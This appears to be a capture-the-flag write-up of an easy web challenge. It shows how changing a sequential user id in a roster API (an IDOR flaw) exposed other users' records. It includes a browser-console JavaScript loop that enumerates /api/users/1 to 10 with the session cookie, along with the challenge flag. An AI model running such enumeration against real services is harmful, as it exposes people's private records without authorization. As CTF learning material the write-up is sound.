# Roster Leak (Web)

**Event:** UNIT7000 CTF | **Category:** Websites | **Difficulty:** Easy | **Date solved:** 29 Nov 2026

---

### In plain English
A site showed each user only their own record, but the number identifying that record could be changed. Changing it revealed other people's records, including the one holding the secret.

> A **flag** is the secret code word hidden in each challenge. Finding it proves the challenge was solved.

### The detailed walkthrough
The rest of this page is the step-by-step version, with the commands I used.

---

### Challenge Description

A roster app signs me in as a **recruit** and shows "my own record," loaded dynamically after page load. The flag lives in a record I'm not supposed to see.

```text
https://0f911cb3665e.unit7000.site/
"Signed in as a recruit. You can see your own record."
```

---

### Reconnaissance

In DevTools → Network on load I saw two JSON calls (the File column shows only the last path segment):

```text
GET /api/me        -> { "id": 7 }     (my recruit id)
GET /api/users/7   -> my full record
```

The record endpoint is `GET /api/users/<id>` and the id comes straight from `/api/me`. Nothing ties the requested id to my session: textbook IDOR. The tell: a caller-controlled, sequential integer id with no ownership check.

---

### Exploitation

1. Confirmed the real endpoint in `app.js`:
   ```javascript
   fetch("/api/me")                 // -> { id: 7 }
   fetch(`/api/users/${me.id}`)     // -> record JSON
   ```

2. Enumerated other ids from the browser console (same-origin, sends my session):
   ```javascript
   (async () => {
     for (let i = 1; i <= 10; i++) {
       const r = await fetch('/api/users/' + i, { credentials: 'include' });
       console.log(i, r.status, await r.text());
     }
   })();
   ```

3. Swapping my id (`7`) for other ids returned other users' records with no authorization check. The privileged record held the flag.

---

### Pivots & Dead Ends

- **Tried:** enumerating bare `/1`..`/10` at the site root → **Result:** every request returned HTTP 200 with the **HTML shell**, not JSON → **Why:** `/‹id›` at root is a SPA catch-all route; the Network "File" column had truncated the real path → **Pivot to:** reading `app.js`, which revealed the true endpoint `/api/users/<id>`.
- **Tried:** a top-level `await` loop in the console → **Result:** `SyntaxError: await is only valid in async functions` → **Why:** console runs the snippet in non-module scope → **Pivot to:** wrapping the loop in an async IIFE.

---

### Solver Script

`roster-leak/solve.js` (browser console)

```javascript
// Run in the DevTools console on the authed tab.
(async () => {
  for (let i = 1; i <= 10; i++) {
    const r = await fetch('/api/users/' + i, { credentials: 'include' });
    console.log(i, r.status, await r.text());
  }
})();
```

---

### Flag

`U7{authz_is_per_object_61b5d37df0}`

---

### Tools Used

- Browser DevTools (Network): found `/api/me` and `/api/users/<id>`
- `app.js` source: confirmed the real endpoint path
- Browser console (fetch): enumerated records by id

---

### Key Takeaways

- Don't trust the Network "File" column: it shows the last path segment only; confirm the full URL in Headers or the client JS.
- A uniform `200 + identical HTML` across an id sweep means you're hitting a SPA catch-all, not the API. Find the real route before concluding.
- IDOR hunt pattern: find the object id in a request, confirm it's caller-controlled and unverified, then increment/swap it.
